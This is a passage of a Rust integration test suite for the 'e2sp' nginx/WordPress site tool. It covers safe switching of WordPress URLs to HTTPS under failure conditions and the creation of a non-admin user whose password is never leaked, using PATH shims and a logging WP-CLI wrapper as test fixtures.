        urls_update(&mut cleanup, &["--ssl"], 0);
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https));
    }

    /// Port 443 is taken by another program: the reload "succeeds" but nginx
    /// keeps its old configuration, so a first `update --ssl` must not switch
    /// WordPress. The printed command finishes once the port is free.
    #[test]
    #[ignore]
    fn test_urls_port_443_taken_never_switches_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_urls_port_443_taken_never_switches_as_root";
        if !x67_may_run(TEST, false) || !e2e_image_or_skip(TEST, "occupies port 443") {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-taken.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));
        // Free once nginx applied the reload that dropped the last HTTPS site.
        let taken = retry_until("port 443 never became free", || {
            std::net::TcpListener::bind("0.0.0.0:443").map_err(|e| e.to_string())
        });

        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert!(stdout.contains("Nginx reloaded successfully"), "{stdout}");
        assert!(
            stderr.contains(&format!("Nginx does not answer {https}")),
            "{stderr}"
        );
        assert_ssl_installed(&cleanup.site);
        assert_eq!(urls_of(&cleanup.site), (http.clone(), http));

        drop(taken);
        urls_update(&mut cleanup, &["--ssl"], 0);
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https));
    }

    /// The no-op in combinations and with hand-changed listen addresses:
    /// `--ssl` never fails a site that already serves HTTPS, the other flags
    /// do their work.
    #[test]
    #[ignore]
    fn test_urls_no_op_with_other_flags_and_listens_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_urls_no_op_with_other_flags_and_listens_as_root";
        if !x67_may_run(TEST, false) || !e2e_image_or_skip(TEST, "needs PHP 8.3") {
            return;
        }
        let mut stat = x67_guard("urls-noop.e2sp.test");
        let domain = stat.site.0;
        x67_ok(&mut stat, &["spawn", domain, "--no-wp", "--ssl"]);
        const NO_OP: &str = "SSL is already enabled";

        let original = std::fs::read_to_string(stat.site.conf()).unwrap();
        let mut listens = vec!["listen 127.0.0.2:443 ssl;"];
        if std::net::TcpListener::bind("[::1]:0").is_ok() {
            listens.push("listen [::1]:443 ssl;");
        }
        for listen in listens {
            let custom = original.replace("listen 443 ssl http2;", listen);
            assert_ne!(custom, original);
            std::fs::write(stat.site.conf(), custom).unwrap();
            reload_nginx_checked();
            let (stdout, _) = urls_update(&mut stat, &["--ssl"], 0);
            assert!(stdout.contains(NO_OP), "{listen}: {stdout}");
        }
        std::fs::write(stat.site.conf(), &original).unwrap();
        reload_nginx_checked();
        https_get(&stat.site, 200);

        let (stdout, _) = urls_update(&mut stat, &["--ssl", "--php", "8.3"], 0);
        assert!(stdout.contains(NO_OP), "{stdout}");
        let conf = std::fs::read_to_string(stat.site.conf()).unwrap();
        assert_eq!(conf.matches("php8.3-fpm.sock").count(), 2, "{conf}");

        let (stdout, _) = urls_update(&mut stat, &["--ssl", "--wp", "--setup"], 0);
        assert!(stdout.contains(NO_OP), "{stdout}");
        assert_https_install(&stat.site, &stdout);
    }

    /// Puts [`WP_CLI_PHAR`] back on drop after [`HiddenWpCli::hide`].
    struct HiddenWpCli;

    impl HiddenWpCli {
        /// Where the phar is parked (same filesystem).
        const PARKED: &'static str = "/usr/local/bin/wp.e2sp-test-parked";

        /// Moves the phar away. Only in the e2e image.
        fn hide() -> Self {
            std::fs::rename(WP_CLI_PHAR, Self::PARKED).unwrap();
            Self
        }
    }

    impl Drop for HiddenWpCli {
        /// Restores the phar.
        fn drop(&mut self) {
            if let Err(e) = std::fs::rename(Self::PARKED, WP_CLI_PHAR) {
                eprintln!("cleanup failed: restore {WP_CLI_PHAR} manually: {e}");
            }
        }
    }

    /// Without WP-CLI `update --ssl` still succeeds, warning that the URLs
    /// were not checked; the printed re-run finishes once WP-CLI is back.
    #[test]
    #[ignore]
    fn test_urls_without_wp_cli_ssl_succeeds_with_warning_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_urls_without_wp_cli_ssl_succeeds_with_warning_as_root";
        if !x67_may_run(TEST, false) || !e2e_image_or_skip(TEST, "moves the WP-CLI phar") {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-nowpcli.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));
        let rerun = format!("sudo e2sp update {domain} --ssl");

        let hidden = HiddenWpCli::hide();
        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert!(stdout.contains("updated successfully"), "{stdout}");
        assert!(stderr.contains("WordPress URLs not checked"), "{stderr}");
        assert!(stderr.contains(&rerun), "{stderr}");
        assert_ssl_installed(&cleanup.site);
        // Still unknown on a re-run: refused, naming only that cause.
        for flags in [&["--ssl"][..], &["--ssl", "--php", "8.5"]] {
            let (_, stderr) = urls_update(&mut cleanup, flags, 1);
            assert!(stderr.contains("✗ WordPress URLs not checked"), "{stderr}");
            assert_eq!(stderr.matches("not checked").count(), 1, "{stderr}");
            assert!(!stderr.contains("SSL seems to already exist"), "{stderr}");
            assert!(!stderr.contains("/etc/nginx/ssl"), "{stderr}");
        }
        drop(hidden);

        assert_eq!(urls_of(&cleanup.site), (http.clone(), http));
        urls_update(&mut cleanup, &["--ssl"], 0);
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https));
    }

    /// A multisite and a WordPress that does not load: SSL succeeds with a
    /// warning and no URL is touched.
    #[test]
    #[ignore]
    fn test_urls_multisite_and_broken_site_only_warn_as_root() {
        let _root = root_test_lock();
        if !x67_may_run(
            "test_urls_multisite_and_broken_site_only_warn_as_root",
            false,
        ) {
            return;
        }
        let mut multi = urls_installed_http_site("urls-multi.e2sp.test");
        urls_wp(&multi.site, &["core", "multisite-convert"]);
        let before = urls_of(&multi.site);
        let (_, stderr) = urls_update(&mut multi, &["--ssl"], 0);
        assert!(stderr.contains("WordPress multisite"), "{stderr}");
        assert_ssl_installed(&multi.site);
        assert_eq!(urls_of(&multi.site), before);

        let mut broken = urls_installed_http_site("urls-broken.e2sp.test");
        urls_add_to_wp_config(&broken.site, "exit( \"\\x1b[2Jgone\" );");
        let (_, stderr) = urls_update(&mut broken, &["--ssl"], 0);
        assert!(stderr.contains('⚠'), "{stderr}");
        assert!(!stderr.contains("\u{1b}[2J"), "{stderr:?}");
        assert_ssl_installed(&broken.site);
    }

    /// The final reload fails after the HTTPS block was written: the URLs
    /// stay on http (HTTPS is not live). The re-run reloads, then switches;
    /// combined with `--php` it also moves the site.
    #[test]
    #[ignore]
    fn test_urls_wait_for_a_successful_reload_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_urls_wait_for_a_successful_reload_as_root";
        if !x67_may_run(TEST, false) || !e2e_image_or_skip(TEST, "wraps nginx, needs PHP 8.3") {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-reload.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));

        // The wrapper lets acme.sh's own reload (the first) through and fails
        // e2sp's.
        let (_shim, path) = urls_path_shim(
            "nginx",
            "marker=$(dirname \"$0\")/reloaded\nif [ \"$1\" = -s ]; then\n  [ -e \"$marker\" ] && { echo refused >&2; exit 1; }\n  touch \"$marker\"\nfi\nexec /usr/sbin/nginx \"$@\"",
        );
        let out = cmd!()
            .args(["update", domain, "--ssl"])
            .env("PATH", path)
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(stderr.contains("Failed to reload Nginx"), "{stderr}");
        assert!(
            stderr.contains(&format!(
                "once Nginx is reloaded: sudo e2sp update {domain} --ssl"
            )),
            "{stderr}"
        );
        assert_eq!(urls_of(&cleanup.site), (http.clone(), http));

        let (stdout, _) = urls_update(&mut cleanup, &["--ssl", "--php", "8.3"], 0);
        assert!(stdout.contains("Nginx reloaded successfully"), "{stdout}");
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https));
        let conf = std::fs::read_to_string(cleanup.site.conf()).unwrap();
        assert_eq!(conf.matches("php8.3-fpm.sock").count(), 2, "{conf}");
        https_get(&cleanup.site, 200);
    }

    /// A directory with an executable `name` (shell `script`) and a `PATH`
    /// that finds it first.
    fn urls_path_shim(name: &str, script: &str) -> (tempfile::TempDir, String) {
        let dir = tempfile::TempDir::new().unwrap();
        let script = format!("#!/bin/sh\n{script}\n");
        write_executable(&dir.path().join(name), script.as_bytes(), 0o755);
        let path = format!(
            "{}:{}",
            dir.path().display(),
            std::env::var("PATH").unwrap()
        );
        (dir, path)
    }

    /// An expired certificate is not live HTTPS on any path (first-time,
    /// no-op, resumed switch, `--setup`): exit 1, the renewal command, URLs
    /// untouched. With a valid certificate the printed re-run finishes.
    #[test]
    #[ignore]
    fn test_urls_expired_certificate_never_switches_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_urls_expired_certificate_never_switches_as_root";
        if !x67_may_run(TEST, false) || !e2e_image_or_skip(TEST, "needs OpenSSL 3.4") {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-expired.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));
        let renew = format!("acme.sh --renew -d {domain} --ecc --force");
        let assert_refused = |stderr: &str| {
            assert!(stderr.contains("has expired"), "{stderr}");
            assert!(stderr.contains(&renew), "{stderr}");
            assert!(!stderr.contains("SSL seems to already exist"), "{stderr}");
            assert!(!stderr.contains("does not answer"), "{stderr}");
        };

        // First-time: a fresh certificate is only ever expired by a wrong
        // clock, so openssl's answer is faked.
        let (_shim, path) = urls_path_shim(
            "openssl",
            "[ \"$1 $2 $3\" = 'x509 -checkend 0' ] && exit 1\nexec /usr/bin/openssl \"$@\"",
        );
        let out = cmd!()
            .args(["update", domain, "--ssl"])
            .env("PATH", path)
            .output()
            .unwrap();
        assert_eq!(out.status.code(), Some(1), "{out:?}");
        assert_refused(&String::from_utf8_lossy(&out.stderr));
        assert_ssl_installed(&cleanup.site);
        assert_eq!(urls_of(&cleanup.site), (http.clone(), http.clone()));

        const EXPIRED: [&str; 4] = [
            "-not_before",
            "20200101000000Z",
            "-not_after",
            "20210101000000Z",
        ];
        // Resumed switch (both URLs are still on http).
        install_certificate(&cleanup.site, &EXPIRED);
        let (_, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert_refused(&stderr);
        assert_eq!(urls_of(&cleanup.site), (http.clone(), http));

        install_certificate(&cleanup.site, &["-days", "30"]);
        urls_update(&mut cleanup, &["--ssl"], 0);
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https.clone()));

        // Nothing left to switch: not a no-op either.
        install_certificate(&cleanup.site, &EXPIRED);
        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert_refused(&stderr);
        assert!(!stdout.contains("already enabled"), "{stdout}");
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https));
    }

    /// Without `openssl` the message says so instead of blaming nginx. The
    /// `PATH` holds only what e2sp needs besides it.
    #[test]
    #[ignore]
    fn test_urls_missing_openssl_is_not_blamed_on_nginx_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_urls_missing_openssl_is_not_blamed_on_nginx_as_root";
        if !x67_may_run(TEST, false) || !e2e_image_or_skip(TEST, "knows the tools' paths") {
            return;
        }
        let mut stat = x67_guard("urls-noopenssl.e2sp.test");
        let domain = stat.site.0;
        x67_ok(&mut stat, &["spawn", domain, "--no-wp", "--ssl"]);
        let bin = tempfile::TempDir::new().unwrap();
        for tool in ["/usr/sbin/nginx", "/usr/local/bin/acme.sh"] {
            let name = std::path::Path::new(tool).file_name().unwrap();
            std::os::unix::fs::symlink(tool, bin.path().join(name)).unwrap();
        }
        let out = cmd!()
            .args(["update", domain, "--ssl"])
            .env("PATH", bin.path())
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(stderr.contains("openssl did not run"), "{stderr}");
        assert!(!stderr.contains("does not answer"), "{stderr}");
    }

    /// `update --setup` with e2sp's HTTPS block commented out: WordPress is
    /// installed with `http` URLs that work, and a warning says why and how to
    /// get `https`; doing that works.
    #[test]
    #[ignore]
    fn test_urls_setup_with_disabled_https_block_uses_http_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_urls_setup_with_disabled_https_block_uses_http_as_root";
        if !x67_may_run(TEST, false) {
            return;
        }
        let mut cleanup = x67_guard("urls-setup-off.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));
        x67_ok(&mut cleanup, &["spawn", domain, "--ssl"]);
        let enabled = std::fs::read_to_string(cleanup.site.conf()).unwrap();
        disable_https_block(&cleanup.site);

        let (_, stderr) = urls_update(&mut cleanup, &["--setup"], 0);
        assert!(
            stderr.contains(&format!("⚠ WordPress will use {http}")),
            "{stderr}"
        );
        assert_eq!(urls_of(&cleanup.site), (http.clone(), http));
        let (_, login) = http_get(domain, "/wp-login.php");
        assert!(login.contains("loginform"), "{login}");

        std::fs::write(cleanup.site.conf(), enabled).unwrap();
        reload_nginx_checked();
        urls_update(&mut cleanup, &["--ssl"], 0);
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https));
    }

    // ===== END update --ssl on an installed WordPress =====

    // ===== BEGIN --setup: the non-admin user =====
    // Uses the P6.7 / URL helpers (`x67_guard`, `x67_run`, `x67_ok`,
    // `urls_wp`). Domains `nonadm-*.e2sp.test`; each spawn downloads
    // wordpress.org. Tests that write the config file or wrap the WP-CLI phar
    // need `E2SP_E2E=1`.

    /// Values of the `Password:` lines in `output`, in order, up to the first
    /// blank (generated passwords have none).
    fn printed_passwords(output: &str) -> Vec<String> {
        output
            .lines()
            .filter_map(|l| l.trim_start().strip_prefix("Password: "))
            .filter_map(|rest| rest.split_whitespace().next())
            .map(str::to_string)
            .collect()
    }

    /// Whether the login form accepts `user`/`password` (302 to wp-admin;
    /// a refused login answers 200 with the form).
    fn can_log_in(site: &SslTestSite, user: &str, password: &str) -> bool {
        let out = std::process::Command::new("curl")
            .args(["-sS", "-o", "/dev/null", "-w", "%{http_code}"])
            .args(["-H", &format!("Host: {}", site.0)])
            .args(["--data-urlencode", &format!("log={user}")])
            .args(["--data-urlencode", &format!("pwd={password}")])
            .arg("http://127.0.0.1/wp-login.php")
            .output()
            .unwrap();
        match String::from_utf8_lossy(&out.stdout).as_ref() {
            "302" => true,
            "200" => false,
            other => panic!("wp-login.php answered {other}: {out:?}"),
        }
    }

    /// Asserts `user` has exactly `role`, whether it may manage options, and
    /// that `password` works (WP-CLI and login form) while a wrong one does not.
    fn assert_wp_user(site: &SslTestSite, user: &str, role: &str, admin: bool, password: &str) {
        assert_eq!(
            urls_wp(site, &["user", "get", user, "--field=roles"]),
            role,
            "{user}"
        );
        let can = format!("--user={user}");
        let manages = urls_wp(
            site,
            &[
                "eval",
                "var_export(current_user_can('manage_options'));",
                &can,
            ],
        );
        assert_eq!(manages, admin.to_string(), "{user}");
        let check = wp_as_web_user(
            &site.root(),
            &["user", "check-password", user, password, "--escape-chars"],
        );
        assert!(check.status.success(), "password of {user} refused");
        assert!(can_log_in(site, user, password), "{user} cannot log in");
        assert!(!can_log_in(site, user, "wrong-password"), "{user}");
    }

    /// Logins of every user of the site, by ID.
    fn wp_logins(site: &SslTestSite) -> Vec<String> {
        urls_wp(
            site,
            &["user", "list", "--field=user_login", "--orderby=ID"],
        )
        .lines()
        .map(str::to_string)
        .collect()
    }

    /// What [`WpCliWrapper`] does with `wp user create`.
    #[derive(Clone, Copy)]
    enum CreateUser {
        /// Runs it.
        Run,
        /// Fails without running it.
        FailBefore,
        /// Runs it, then reports a failure.
        FailAfter,
    }

    /// Replaces the WP-CLI phar by a script that logs its argv and
    /// environment, then runs the real one (see [`CreateUser`]). The phar is
    /// put back on drop. Only in the e2e image.
    struct WpCliWrapper {
        /// Restores the phar over the script.
        _phar: HiddenWpCli,
        /// Holds the log.
        dir: tempfile::TempDir,
    }

    impl WpCliWrapper {
        /// Installs the script.
        fn install(create: CreateUser) -> Self {
            use std::os::unix::fs::PermissionsExt;
            let chmod = |path: &std::path::Path, mode| {
                std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
            };
            let dir = tempfile::tempdir().unwrap();
            let log = dir.path().join("log");
            std::fs::write(&log, "").unwrap();
            // www-data appends to it.
            chmod(dir.path(), 0o755);
            chmod(&log, 0o666);
            let on_create = match create {
                CreateUser::Run => "",
                CreateUser::FailBefore => "fwrite(STDERR, \"Error: injected\\n\"); exit(1);",
                CreateUser::FailAfter => {
                    "proc_close(proc_open([PHP_BINARY, ...$real], [STDIN, STDOUT, STDERR], $p));\n\
                     fwrite(STDERR, \"Error: injected\\n\"); exit(1);"
                }
            };
            let script = format!(
                "<?php\n\
                 file_put_contents('{}', json_encode([$argv, getenv()], JSON_UNESCAPED_SLASHES) . \"\\n\", FILE_APPEND);\n\
                 $real = ['{}', ...array_slice($argv, 1)];\n\
                 if (in_array('user', $argv, true) && in_array('create', $argv, true)) {{ {on_create} }}\n\
                 pcntl_exec(PHP_BINARY, $real);\n\
                 exit(99);\n",
                log.display(),
                HiddenWpCli::PARKED,
            );
            let phar = HiddenWpCli::hide();
            std::fs::write(WP_CLI_PHAR, script).unwrap();
            chmod(std::path::Path::new(WP_CLI_PHAR), 0o755);
            Self { _phar: phar, dir }
        }

        /// Every logged call, one JSON line (argv, environment) each.
        fn log(&self) -> String {
            std::fs::read_to_string(self.dir.path().join("log")).unwrap()
        }
    }

    /// The command below the `# <label>` comment of `stderr`, as printed.
    fn printed_command<'a>(stderr: &'a str, label: &str) -> &'a str {
        let comment = format!("    # {label}");
        stderr
            .lines()
            .skip_while(|l| !l.starts_with(&comment))
            .nth(1)
            .unwrap_or_else(|| panic!("no command for {label:?} in:\n{stderr}"))
    }

    /// Runs, as printed, the command below the `# <label>` comment of
    /// `stderr`, with `VALUE` set to `value`.
    fn run_printed_command(stderr: &str, label: &str, value: &str) -> std::process::Output {
        std::process::Command::new("sh")
            .args(["-c", printed_command(stderr, label)])
            .env("VALUE", value)
            .output()
            .unwrap()
    }

    /// Profiles of the non-admin tests: custom values (with characters
    /// WordPress escapes in the password), no second user, and one whose
    /// logins collide.
    const NON_ADMIN_TOML: &str = r#"[profiles.custom]
non_admin_user = "Jane Doe"
non_admin_email = "jane@{site}"
non_admin_role = "editor"
non_admin_password = "Jane's \"QA\" \\ pass 1"

[profiles.off]
non_admin = false

[profiles.collision]
admin_user = "Non-Admin"
"#;

    /// `non_admin_password` of the `custom` profile in [`NON_ADMIN_TOML`].
    const NON_ADMIN_PASSWORD: &str = r#"Jane's "QA" \ pass 1"#;

    /// `spawn --setup` creates `test` (administrator) and `non-admin`
    /// (contributor) with different working passwords, each printed exactly
    /// once and never in a WP-CLI argv or environment.
    #[test]
    #[ignore]
    fn test_non_admin_spawn_creates_both_users_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_non_admin_spawn_creates_both_users_as_root";
        if !e2e_image_or_skip(TEST, "wraps the WP-CLI phar") {
            return;
        }
        let mut cleanup = x67_guard("nonadm-spawn.e2sp.test");
        let domain = cleanup.site.0;
        let wrapper = WpCliWrapper::install(CreateUser::Run);
        let (code, stdout, stderr) = x67_run(&mut cleanup, &["spawn", domain, "--setup"]);
        let log = wrapper.log();
        drop(wrapper);
        assert_eq!(code, Some(0), "{stderr}");

        let passwords = printed_passwords(&stdout);
        assert_eq!(passwords.len(), 2, "{stdout}");
        assert_ne!(passwords[0], passwords[1]);
        assert!(log.contains(r#""user","create","non-admin""#), "{log}");
        for password in &passwords {
            assert_eq!(password.len(), 24);
            assert_eq!(stdout.matches(password.as_str()).count(), 1);
            assert!(!stderr.contains(password.as_str()), "{stderr}");
            assert!(!log.contains(password.as_str()), "{log}");
        }
        assert!(stdout.contains("Role:     administrator"), "{stdout}");
        assert!(stdout.contains("Role:     contributor"), "{stdout}");

        assert_eq!(wp_logins(&cleanup.site), ["test", "non-admin"]);
        let site = &cleanup.site;
        assert_wp_user(site, "test", "administrator", true, &passwords[0]);
        assert_wp_user(site, "non-admin", "contributor", false, &passwords[1]);
        assert_eq!(
            urls_wp(site, &["user", "get", "non-admin", "--field=user_email"]),
            format!("non-admin@{domain}")
        );
    }

    /// A profile sets every value of the second user or disables it, for
    /// `spawn` and `update`; one whose logins collide is refused by both
    /// before any change. Profile passwords are never printed.
    #[test]
    #[ignore]
    fn test_non_admin_profiles_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_non_admin_profiles_as_root";
        if !e2e_image_or_skip(TEST, &format!("writes {E2SP_CONFIG_FILE}")) {
            return;
        }
        let _config = ConfigFileGuard::install(NON_ADMIN_TOML);
        let mut spawned = x67_guard("nonadm-custom.e2sp.test");
        let mut updated = x67_guard("nonadm-off.e2sp.test");
        let (spawn_site, update_site) = (spawned.site.0, updated.site.0);
        let refusal = "  - non_admin_user: must differ from admin_user";

        let colliding = ["--setup", "--profile", "collision"];
        let args = [&["spawn", spawn_site][..], &colliding].concat();
        let (code, _, stderr) = x67_run(&mut spawned, &args);
        assert_eq!(code, Some(1), "{stderr}");
        assert!(stderr.contains(refusal), "{stderr}");
        assert!(stderr.ends_with("Nothing was created.\n"), "{stderr}");
        assert_eq!(spawned.site.site_leftovers(), Vec::<String>::new());

        let args = ["spawn", spawn_site, "--setup", "--profile", "custom"];
        let stdout = x67_ok(&mut spawned, &args);
        assert!(!stdout.contains(NON_ADMIN_PASSWORD), "printed a secret");
        assert!(stdout.contains("User:     Jane Doe"), "{stdout}");
        assert!(stdout.contains("Role:     editor"), "{stdout}");
        assert!(
            stdout.contains("Password: from profile 'custom'"),
            "{stdout}"
        );
        assert_wp_user(
            &spawned.site,
            "Jane Doe",
            "editor",
            false,
            NON_ADMIN_PASSWORD,
        );
        assert_eq!(
            urls_wp(
                &spawned.site,
                &["user", "get", "Jane Doe", "--field=user_email"]
            ),
            format!("jane@{spawn_site}")
        );

        x67_ok(&mut updated, &["spawn", update_site, "--no-wp"]);
        let args = [&["update", update_site, "--wp"][..], &colliding].concat();
        let (code, _, stderr) = x67_run(&mut updated, &args);
        assert_eq!(code, Some(1), "{stderr}");
        assert!(stderr.contains(refusal), "{stderr}");
        assert!(stderr.ends_with("Nothing was changed.\n"), "{stderr}");
        assert!(!std::path::Path::new(&format!("{}/wp-config.php", updated.site.root())).exists());
        assert!(!database_exists(&updated.site.db_name()));

        let args = ["update", update_site, "--wp", "--setup", "--profile", "off"];
        let stdout = x67_ok(&mut updated, &args);
        assert_eq!(printed_passwords(&stdout).len(), 1, "{stdout}");
        assert!(!stdout.contains("non-admin"), "{stdout}");
        assert_eq!(wp_logins(&updated.site), ["test"]);
    }

    /// A failing `user create` reverts the whole spawn, whether or not
    /// WordPress stored the user; no password is printed.
    #[test]
    #[ignore]
    fn test_non_admin_failure_reverts_spawn_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_non_admin_failure_reverts_spawn_as_root";
        if !e2e_image_or_skip(TEST, "wraps the WP-CLI phar") {
            return;
        }
        let mut cleanup = x67_guard("nonadm-fail.e2sp.test");
        let domain = cleanup.site.0;
        for create in [CreateUser::FailBefore, CreateUser::FailAfter] {
            let _wrapper = WpCliWrapper::install(create);
            let (code, stdout, stderr) = x67_run(&mut cleanup, &["spawn", domain, "--setup"]);
            assert_eq!(code, Some(1), "{stdout}{stderr}");
            assert!(
                stderr.contains("✗ WordPress setup step 'create user non-admin' failed"),
                "{stderr}"
            );
            assert!(stderr.contains("reverting changes"), "{stderr}");
            // The echo of `--prompt` never reaches the user either.
            for output in [&stdout, &stderr] {
                assert!(!output.contains("Password"), "{output}");
                assert!(!output.contains("user_pass"), "{output}");
            }
            assert_eq!(cleanup.site.site_leftovers(), Vec::<String>::new());
        }
    }

    /// `update --wp --setup` creates both users. When `user create` fails, the
    /// admin login is printed and the printed commands finish the job, both
    /// when the user is missing and when WordPress had stored it without role.
    #[test]
    #[ignore]
    fn test_non_admin_update_and_manual_finish_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_non_admin_update_and_manual_finish_as_root";
        if !e2e_image_or_skip(TEST, "wraps the WP-CLI phar") {
            return;
        }
        let mut good = x67_guard("nonadm-update.e2sp.test");
        let mut missing = x67_guard("nonadm-missing.e2sp.test");
        let mut stored = x67_guard("nonadm-stored.e2sp.test");
        for cleanup in [&mut good, &mut missing, &mut stored] {
            let domain = cleanup.site.0;
            x67_ok(cleanup, &["spawn", domain, "--no-wp"]);
        }

        let (stdout, _) = urls_update(&mut good, &["--wp", "--setup"], 0);
        let passwords = printed_passwords(&stdout);
        assert_eq!(passwords.len(), 2, "{stdout}");
        assert_wp_user(&good.site, "test", "administrator", true, &passwords[0]);
        assert_wp_user(&good.site, "non-admin", "contributor", false, &passwords[1]);

        let wrapper = WpCliWrapper::install(CreateUser::FailBefore);
        let (_, stderr) = urls_update(&mut missing, &["--wp", "--setup"], 1);
        drop(wrapper);
        let admin = &printed_passwords(&stderr)[0];
        assert_wp_user(&missing.site, "test", "administrator", true, admin);
        assert_eq!(wp_logins(&missing.site), ["test"]);
        assert!(stderr.contains("set VALUE to a new password"), "{stderr}");
        let made = run_printed_command(&stderr, "create user non-admin", "Chosen-pass-1");
        assert!(made.status.success(), "{made:?}");
        assert_wp_user(
            &missing.site,
            "non-admin",
            "contributor",
            false,
            "Chosen-pass-1",
        );

        let wrapper = WpCliWrapper::install(CreateUser::FailAfter);
        let (_, stderr) = urls_update(&mut stored, &["--wp", "--setup"], 1);
        drop(wrapper);
        // As if WP-CLI had been killed before it stored the role.
        let strip = ["user", "remove-role", "non-admin", "contributor"];
        urls_wp(&stored.site, &strip);
        let again = run_printed_command(&stderr, "create user non-admin", "Chosen-pass-1");
        assert!(!again.status.success(), "{again:?}");
        let refused = String::from_utf8_lossy(&again.stderr).into_owned();
        assert!(refused.contains("already registered"), "{refused}");
        let role = run_printed_command(&stderr, "set role of user non-admin", "");
        assert!(role.status.success(), "{role:?}");
        let passwords = printed_passwords(&stderr);
        assert_eq!(passwords.len(), 2, "{stderr}");
        assert_wp_user(
            &stored.site,
            "non-admin",
            "contributor",
            false,
            &passwords[1],
        );
    }

    // ===== END --setup: the non-admin user =====

    // ===== Helper Functions =====

    /// Check if running as root (same logic as main.rs)
    fn is_running_as_root() -> bool {
        #[cfg(unix)]
        {
            unsafe { libc::geteuid() == 0 }
        }
        #[cfg(not(unix))]
        {
            false
        }
    }

    /// Check if acme.sh is installed
    fn has_acme_sh() -> bool {
        std::process::Command::new("acme.sh")
            .arg("--version")
            .output()
            .map(|o| o.status.success())
            .unwrap_or(false)
    }

    // ===== BEGIN P6.8: root-test safety (shared helpers + moved root branches) =====
    // Rules for every `#[ignore]`d test in this file (all need root): its
    // first statement is `let _root = root_test_lock();` (enforced by
    // `test_every_ignored_test_takes_the_root_lock`), so root tests are safe
    // with any `--test-threads`; it works only on its own dedicated
    // `*.e2sp.test` name(s) after a freshness check, behind a cleanup guard;
    // tests that make e2sp `--issue` are gated by `fake_acme_or_skip` or one
    // of the Pebble gates.

    /// Marker comment e2sp writes into a managed HTTP server block.
    const HTTP_CONFIG_MARKER: &str = "######E2SP-HTTP-CONFIGURATION######";

    /// Marker comment e2sp writes into a managed HTTPS server block.
    const HTTPS_CONFIG_MARKER: &str = "######E2SP-HTTPS-CONFIGURATION######";

    /// Calls `attempt` up to 25 times, 200 ms apart (~5 s: `nginx -s reload`
    /// is asynchronous), until it returns `Ok`. Returns that value; panics
    /// with `failure` and the last `Err` text otherwise.
    fn retry_until<T>(failure: &str, mut attempt: impl FnMut() -> Result<T, String>) -> T {
        let mut last = String::new();
        for _ in 0..25 {
            match attempt() {
                Ok(value) => return value,
                Err(response) => last = response,
            }
            std::thread::sleep(std::time::Duration::from_millis(200));
        }
        panic!("{failure}:\n{last}");
    }

    /// Asserts `site`'s active config is a managed HTTP-only one.
    fn assert_managed_http_only(site: &SslTestSite) {
        let conf = std::fs::read_to_string(site.conf()).unwrap();
        assert!(conf.contains(HTTP_CONFIG_MARKER), "{conf}");
        assert!(!conf.contains(HTTPS_CONFIG_MARKER), "{conf}");
    }

    /// Root branch of `test_spawn_site_basic_requires_privileges`: a plain
    /// `spawn` creates a managed HTTP-only WordPress site (`wp-config.php`,
    /// DB) that nginx serves (installer redirect). Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_spawn_site_basic_requires_privileges_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-spawn-wp.e2sp.test");
        life.spawn(&[]);
        assert_managed_http_only(&life.site);
        assert!(std::path::Path::new(&format!("{}/wp-config.php", life.site.root())).is_file());
        assert!(database_exists(&life.site.db_name()));
        assert_serves_wp_installer(life.site.0);
    }

    /// Root branch of `test_spawn_site_with_valid_domain`: `spawn --no-wp`
    /// creates a managed HTTP-only static site (no `wp-config.php`, no DB)
    /// that nginx serves (landing page).
    #[test]
    #[ignore]
    fn test_spawn_site_with_valid_domain_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-spawn-static.e2sp.test");
        life.spawn(&["--no-wp"]);
        assert_managed_http_only(&life.site);
        assert!(!std::path::Path::new(&format!("{}/wp-config.php", life.site.root())).exists());
        assert!(!database_exists(&life.site.db_name()));
        assert_serves_static_index(life.site.0);
    }

    /// Root branch of `test_update_requires_privileges`: `update --wp` of a
    /// site that does not exist is refused (exit 1, "does not exist") and
    /// creates nothing.
    #[test]
    #[ignore]
    fn test_update_requires_privileges_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-update-missing.e2sp.test");
        // The name was fresh: anything there after the update is ours.
        life.delete_site = true;
